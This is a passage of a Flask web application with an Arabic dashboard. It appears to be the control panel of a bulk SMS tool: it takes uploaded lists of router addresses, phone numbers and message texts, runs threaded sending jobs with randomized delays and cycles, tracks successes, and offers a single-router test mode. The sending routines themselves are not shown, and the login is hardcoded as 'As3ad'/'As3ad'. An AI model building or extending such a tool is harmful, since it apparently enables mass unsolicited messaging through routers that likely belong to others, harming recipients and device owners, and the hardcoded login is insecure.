  const file = document.getElementById('tPhonesFile').files[0];
  if (!file) { alert('اختر ملف أرقام'); return; }
  const fd = new FormData();
  fd.append('file', file);
  const r = await fetch('/api/test/save-phones', {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('tPhonesInfo').innerText = d.message || d.error || '';
  refreshAll();
}
async function saveTestTexts() {
  const file = document.getElementById('tTextsFile').files[0];
  if (!file) { alert('اختر ملف نصوص'); return; }
  const fd = new FormData();
  fd.append('file', file);
  const r = await fetch('/api/test/save-texts', {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('tTextsInfo').innerText = d.message || d.error || '';
  refreshAll();
}
async function startTest() {
  const target = document.getElementById('tTarget').value.trim();
  if (!target) { alert('أدخل عنوان الراوتر'); return; }
  const body = {
    target,
    delay_between_messages: parseInt(document.getElementById('tDelay').value) || 10
  };
  const r = await fetch('/api/test/start', {
    method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify(body)
  });
  const d = await r.json();
  if (!r.ok) { alert(d.error || 'خطأ'); return; }
  startPolling();
  refreshAll();
}
async function stopTest() {
  await fetch('/api/test/stop', {method:'POST'});
  refreshAll();
}
async function resetTest() {
  if (!confirm('تصفير اختبار الراوتر؟ (الأرقام والنصوص والعنوان يبقون)')) return;
  const r = await fetch('/api/test/reset', {method:'POST'});
  const d = await r.json();
  if (d.error) { alert(d.error); return; }
  refreshAll();
}
function downloadTestSuccess() { window.location.href = '/api/test/download-success'; }

/* ---------- Render ---------- */
function updateBadges() {
  for (const s of [1, 2, 3]) {
    const d = slotStatus[s];
    const badge = document.getElementById('badge' + s);
    if (!d) { badge.textContent = ''; continue; }
    if (d.running) badge.textContent = `🟡 ${d.done}/${d.total}`;
    else if (d.success > 0) badge.textContent = `${d.success}✓`;
    else badge.textContent = '';
  }
  const badgeT = document.getElementById('badgeTest');
  if (testStatus) {
    if (testStatus.running) badgeT.textContent = `🟡 ${testStatus.done}/${testStatus.total}`;
    else if (testStatus.success > 0) badgeT.textContent = `${testStatus.success}✓`;
    else badgeT.textContent = '';
  }
}

function renderActiveStats() {
  const d = slotStatus[activeSlot];
  if (!d) return;
  document.getElementById('sTotal').innerText = d.total || 0;
  document.getElementById('sDone').innerText = d.done || 0;
  document.getElementById('sSuccess').innerText = d.success || 0;
  document.getElementById('sFailed').innerText = d.failed || 0;
  const pct = d.total ? Math.round((d.done / d.total) * 100) : 0;
  document.getElementById('prog').style.width = pct + '%';
  let line = d.running ? '🟡 يعمل الآن' : '⚪ متوقف';
  if (d.current_cycle > 0 && d.cycles > 0) line += ` | دورة: ${d.current_cycle}/${d.cycles}`;
  if (d.current_target) line += ' | ' + d.current_target;
  if (d.started_at) line += ' | بدأ: ' + d.started_at;
  if (d.targets_count !== undefined) line += ' | عناوين: ' + d.targets_count;
  if (d.phones_count !== undefined) line += ' | أرقام: ' + d.phones_count;
  if (d.texts_count !== undefined) line += ' | نصوص: ' + d.texts_count;
  document.getElementById('statusLine').innerText = line;
  document.getElementById('btnStart').disabled = !!d.running;
  document.getElementById('btnStop').disabled = !d.running;
}

function renderTestStats() {
  if (!testStatus) return;
  const d = testStatus;
  document.getElementById('tTotal').innerText = d.total || 0;
  document.getElementById('tDone').innerText = d.done || 0;
  document.getElementById('tSuccess').innerText = d.success || 0;
  document.getElementById('tFailed').innerText = d.failed || 0;
  const pct = d.total ? Math.round((d.done / d.total) * 100) : 0;
  document.getElementById('tProg').style.width = pct + '%';
  let line = d.running ? '🟡 يعمل الآن' : '⚪ متوقف';
  if (d.current_phone) line += ' | ' + d.current_phone;
  if (d.target) line += ' | راوتر: ' + d.target;
  if (d.started_at) line += ' | بدأ: ' + d.started_at;
  if (d.phones_count !== undefined) line += ' | أرقام: ' + d.phones_count;
  if (d.texts_count !== undefined) line += ' | نصوص: ' + d.texts_count;
  if (d.remaining_count !== undefined) line += ' | متبقي: ' + d.remaining_count;
  document.getElementById('tStatusLine').innerText = line;
  document.getElementById('tBtnStart').disabled = !!d.running;
  document.getElementById('tBtnStop').disabled = !d.running;
}

async function refreshAll() {
  try {
    const [r1, r2, r3, rt] = await Promise.all([
      fetch('/api/status/1').then(r => r.json()),
      fetch('/api/status/2').then(r => r.json()),
      fetch('/api/status/3').then(r => r.json()),
      fetch('/api/test/status').then(r => r.json())
    ]);
    slotStatus[1] = r1;
    slotStatus[2] = r2;
    slotStatus[3] = r3;
    testStatus = rt;
    updateBadges();
    if (activeSlot === 'test') renderTestStats();
    else renderActiveStats();
  } catch (e) {}
}

let pollTimer = null;
function startPolling() {
  if (pollTimer) return;
  pollTimer = setInterval(async () => {
    await refreshAll();
    const anyRunning = slotStatus[1]?.running || slotStatus[2]?.running ||
                       slotStatus[3]?.running || testStatus?.running;
    if (!anyRunning) {
      clearInterval(pollTimer);
      pollTimer = null;
    }
  }, 3000);
}

async function initSettings() {
  try {
    const r = await fetch('/api/settings');
    const d = await r.json();
    for (const s of [1, 2, 3]) {
      const sd = d[s] || {};
      forms[s] = {
        msgPerIp: sd.messages_per_ip || 1,
        cycles: sd.cycles || 1,
        delayBetweenRouters: sd.delay_between_routers || 30,
        delayMin: sd.delay_min || 8,
        delayMax: sd.delay_max || 18
      };
    }
    const ts = d.test || {};
    testForm = {
      target: ts.target || '',
      delay: ts.delay_between_messages || 10
    };
    if (activeSlot === 'test') writeTestForm(testForm);
    else writeForm(forms[activeSlot]);
  } catch (e) {}
}

(async () => {
  await initSettings();
  await refreshAll();
  const anyRunning = slotStatus[1]?.running || slotStatus[2]?.running ||
                     slotStatus[3]?.running || testStatus?.running;
  if (anyRunning) startPolling();
})();
</script>
</body>
</html>
"""

# ====================== المسارات ======================

@app.route("/")
def index():
    if not session.get("logged_in"):
        return redirect(url_for("login"))
    return render_template_string(DASHBOARD_HTML)

@app.route("/login", methods=["GET", "POST"])
def login():
    error = None
    if request.method == "POST":
        if request.form.get("username") == "As3ad" and request.form.get("password") == "As3ad":
            session["logged_in"] = True
            return redirect(url_for("index"))
        error = "بيانات الدخول غير صحيحة"
    return render_template_string(LOGIN_HTML, error=error)

@app.route("/logout")
def logout():
    session.pop("logged_in", None)
    return redirect(url_for("login"))

# ---------- Slot: Save files ----------
@app.route("/api/save-targets/<int:slot>", methods=["POST"])
@require_login
def api_save_targets(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    lines = []
    f = request.files.get("file")
    if f and f.filename:
        content = f.read().decode("utf-8", errors="ignore")
        lines.extend([l.strip() for l in content.splitlines() if l.strip()])
    paste = request.form.get("paste", "")
    if paste:
        lines.extend([l.strip() for l in paste.splitlines() if l.strip()])
    cleaned = []
    for l in lines:
        n = normalize_target(l)
        if n:
            cleaned.append(n)
    cleaned = list(dict.fromkeys(cleaned))
    with open(slot_files(slot)["targets"], "w", encoding="utf-8") as fh:
        fh.write("\n".join(cleaned) + "\n")
    return jsonify({"message": f"تم حفظ {len(cleaned)} عنوان", "count": len(cleaned)})

@app.route("/api/save-phones/<int:slot>", methods=["POST"])
@require_login
def api_save_phones(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    f = request.files.get("file")
    if not f:
        return jsonify({"message": "لا يوجد ملف"}), 400
    content = f.read().decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip() and not l.strip().startswith("#")]
    if not lines:
        return jsonify({"message": "الملف فارغ"}), 400
    with open(slot_files(slot)["phones"], "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")
    return jsonify({"message": f"تم حفظ {len(lines)} رقم"})

@app.route("/api/save-texts/<int:slot>", methods=["POST"])
@require_login
def api_save_texts(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    f = request.files.get("file")
    if not f:
        return jsonify({"message": "لا يوجد ملف"}), 400
    content = f.read().decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip()]
    if not lines:
        return jsonify({"message": "الملف فارغ"}), 400
    with open(slot_files(slot)["texts"], "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")
    return jsonify({"message": f"تم حفظ {len(lines)} نص"})

# ---------- Slot: Start/Stop/Reset ----------
@app.route("/api/start/<int:slot>", methods=["POST"])
@require_login
def api_start(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    job = current_jobs[slot]
    if job.get("running"):
        return jsonify({"error": "هذا التبويب يعمل بالفعل"}), 400
    data = request.json or {}

    files = slot_files(slot)
    targets = load_lines(files["targets"])
    if not targets:
        return jsonify({"error": "لا يوجد عناوين في هذا التبويب"}), 400
    phones = load_lines(files["phones"])
    if not phones:
        return jsonify({"error": "لا يوجد ملف أرقام"}), 400
    texts = load_lines(files["texts"])
    if not texts:
        return jsonify({"error": "لا يوجد ملف نصوص"}), 400

    messages_per_ip = max(1, min(20, int(data.get("messages_per_ip", 1))))
    cycles = max(1, min(50, int(data.get("cycles", 1))))
    delay_min = max(3, int(data.get("delay_min", 8)))
    delay_max = max(delay_min + 1, int(data.get("delay_max", 18)))
    delay_between_routers = max(0, min(3600, int(data.get("delay_between_routers", 30))))

    save_json(files["settings"], {
        "messages_per_ip": messages_per_ip,
        "cycles": cycles,
        "delay_min": delay_min,
        "delay_max": delay_max,
        "delay_between_routers": delay_between_routers,
    })

    t = threading.Thread(
        target=run_job,
        args=(slot, messages_per_ip, cycles, delay_min, delay_max, delay_between_routers),
        daemon=True
    )
    t.start()
    return jsonify({
        "status": "started", "slot": slot,
        "targets": len(targets), "phones": len(phones),
        "texts": len(texts), "cycles": cycles,
    })

@app.route("/api/stop/<int:slot>", methods=["POST"])
@require_login
def api_stop(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    with job_locks[slot]:
        current_jobs[slot]["stop_requested"] = True
    save_slot_job(slot)
    return jsonify({"status": "stopping"})

@app.route("/api/reset/<int:slot>", methods=["POST"])
@require_login
def api_reset(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    if current_jobs[slot].get("running"):
        return jsonify({"error": "أوقف المهمة أولاً"}), 400
    files = slot_files(slot)
    for k in ("checked", "success", "job"):
        if os.path.exists(files[k]):
            os.remove(files[k])
    with job_locks[slot]:
        current_jobs[slot].update(new_job_state())
    return jsonify({"status": "reset"})

# ---------- Slot: Status ----------
@app.route("/api/status/<int:slot>")
@require_login
def api_status(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    files = slot_files(slot)
    with job_locks[slot]:
        job_snapshot = dict(current_jobs[slot])
    disk = load_json(files["job"], {})

    status = job_snapshot if job_snapshot.get("running") else (disk if disk else job_snapshot)
    status["success"] = load_success_count(slot)
    already = load_checked(slot)
    all_t = load_lines(files["targets"])
    remaining = [t for t in all_t if normalize_target(t) not in already]
    status["targets_count"] = len(all_t)
    status["phones_count"] = len(load_lines(files["phones"]))
    status["texts_count"] = len(load_lines(files["texts"]))
    status["remaining_count"] = len(remaining)
    status["checked_count"] = len(already)
    if not status.get("running"):
        status["total"] = len(remaining) * status.get("cycles", 1)
        status["done"] = len(already)
        status["failed"] = 0
    return jsonify(status)

# ---------- Settings ----------
@app.route("/api/settings")
@require_login
def api_settings():
    return jsonify({
        "1": load_json(slot_files(1)["settings"], {}),
        "2": load_json(slot_files(2)["settings"], {}),
        "3": load_json(slot_files(3)["settings"], {}),
        "test": load_json(test_files()["settings"], {}),
    })

# ---------- Slot: Download success ----------
@app.route("/api/download-success/<int:slot>")
@require_login
def api_download_success(slot):
    if not valid_slot(slot):
        return "invalid slot", 400
    path = slot_files(slot)["success"]
    if not os.path.exists(path):
        return "لا توجد نتائج", 404
    with open(path, "r", encoding="utf-8") as f:
        content = f.read()
    return Response(
        content, mimetype="text/plain",
        headers={"Content-Disposition": f"attachment;filename=sms_success_{slot}.txt"}
    )

# ====================== Test routes ======================

@app.route("/api/test/save-target", methods=["POST"])
@require_login
def api_test_save_target():
    data = request.json or {}
    target = (data.get("target") or "").strip()
    if not target:
        return jsonify({"error": "العنوان مطلوب"}), 400
    n = normalize_target(target)
    if not n:
        return jsonify({"error": "عنوان غير صالح"}), 400
    settings = load_json(test_files()["settings"], {})
    settings["target"] = n
    save_json(test_files()["settings"], settings)
    with open(test_files()["target"], "w", encoding="utf-8") as f:
        f.write(n + "\n")
    return jsonify({"message": f"تم الحفظ: {n}", "target": n})

@app.route("/api/test/save-phones", methods=["POST"])
@require_login
def api_test_save_phones():
    f = request.files.get("file")
    if not f:
        return jsonify({"message": "لا يوجد ملف"}), 400
    content = f.read().decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip() and not l.strip().startswith("#")]
    if not lines:
        return jsonify({"message": "الملف فارغ"}), 400
    with open(test_files()["phones"], "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")
    return jsonify({"message": f"تم حفظ {len(lines)} رقم"})

@app.route("/api/test/save-texts", methods=["POST"])
@require_login
def api_test_save_texts():
    f = request.files.get("file")
    if not f:
        return jsonify({"message": "لا يوجد ملف"}), 400
    content = f.read().decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip()]
    if not lines:
        return jsonify({"message": "الملف فارغ"}), 400
    with open(test_files()["texts"], "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")
    return jsonify({"message": f"تم حفظ {len(lines)} نص"})

@app.route("/api/test/start", methods=["POST"])
@require_login
def api_test_start():
    if test_job.get("running"):
        return jsonify({"error": "الاختبار يعمل بالفعل"}), 400
    data = request.json or {}
    target_raw = (data.get("target") or "").strip()
    if not target_raw:
        return jsonify({"error": "أدخل عنوان الراوتر"}), 400
    target = normalize_target(target_raw)
    if not target:
        return jsonify({"error": "عنوان غير صالح"}), 400

    files = test_files()
    phones = load_lines(files["phones"])
    if not phones:
        return jsonify({"error": "ارفع ملف الأرقام أولاً"}), 400
    texts = load_lines(files["texts"])
    if not texts:
        return jsonify({"error": "ارفع ملف النصوص أولاً"}), 400

    already = load_test_checked()
    remaining = [p for p in phones if p not in already]
    if not remaining:
        return jsonify({"error": "كل الأرقام تم اختبارها. اضغط تصفير لإعادة الاختبار"}), 400

    delay = max(1, min(600, int(data.get("delay_between_messages", 10))))

    save_json(files["settings"], {
        "target": target,
        "delay_between_messages": delay,
    })
    with open(files["target"], "w", encoding="utf-8") as f:
        f.write(target + "\n")

    t = threading.Thread(target=run_test_job, args=(target, delay), daemon=True)
    t.start()
    return jsonify({
        "status": "started", "target": target,
        "phones": len(phones), "remaining": len(remaining),
        "texts": len(texts)
    })

@app.route("/api/test/stop", methods=["POST"])
@require_login
def api_test_stop():
    with test_job_lock:
        test_job["stop_requested"] = True
    save_test_job()
    return jsonify({"status": "stopping"})

@app.route("/api/test/reset", methods=["POST"])
@require_login
def api_test_reset():
    if test_job.get("running"):
        return jsonify({"error": "أوقف الاختبار أولاً"}), 400
    files = test_files()
    for k in ("checked", "success", "job"):
        if os.path.exists(files[k]):
            os.remove(files[k])
    with test_job_lock:
        test_job.update(new_test_job_state())
    return jsonify({"status": "reset"})

@app.route("/api/test/status")
@require_login
def api_test_status():
    files = test_files()
    with test_job_lock:
        job = dict(test_job)

    checked = load_test_checked()
    all_phones = load_lines(files["phones"])
    remaining = [p for p in all_phones if p not in checked]
    success_count = len(load_lines(files["success"]))
    settings = load_json(files["settings"], {})

    status = job.copy()
    status["phones_count"] = len(all_phones)
    status["checked_count"] = len(checked)
    status["remaining_count"] = len(remaining)
    status["texts_count"] = len(load_lines(files["texts"]))
    status["success"] = success_count
    status["failed"] = len(checked) - success_count
    status["target"] = job.get("target") or settings.get("target", "")

    if not status.get("running"):
        status["total"] = len(remaining)
        status["done"] = len(checked)

    return jsonify(status)

@app.route("/api/test/download-success")
@require_login
def api_test_download_success():
    path = test_files()["success"]
    if not os.path.exists(path):
        return "لا توجد نتائج", 404
    with open(path, "r", encoding="utf-8") as f:
        content = f.read()
    return Response(
        content, mimetype="text/plain",
        headers={"Content-Disposition": "attachment;filename=test_success.txt"}
    )

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
